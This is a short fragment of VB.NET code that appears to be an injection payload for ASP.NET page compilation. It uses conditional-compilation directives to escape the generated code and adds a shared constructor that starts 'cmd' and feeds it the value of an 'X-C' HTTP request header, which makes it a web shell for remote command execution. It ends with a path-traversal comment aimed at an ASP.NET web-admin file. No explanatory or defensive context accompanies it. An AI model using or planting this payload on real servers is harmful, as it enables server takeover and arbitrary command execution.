:",1)
#If P=0
End Sub
Shared Sub New
Dim p As New System.Diagnostics.Process
p.StartInfo.FileName="cmd"
p.StartInfo.RedirectStandardInput=True
p.StartInfo.UseShellExecute=False
p.Start()
p.StandardInput.WriteLine(HttpContext.Current.Request.Headers("X-C"))
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'572de030/.../.../.../.../.../.../.../.../Windows/Microsoft.NET/Framework/v4.0.30319/ASP.NETWebAdminFiles/default.aspx/sssssssssssssssssssss/..
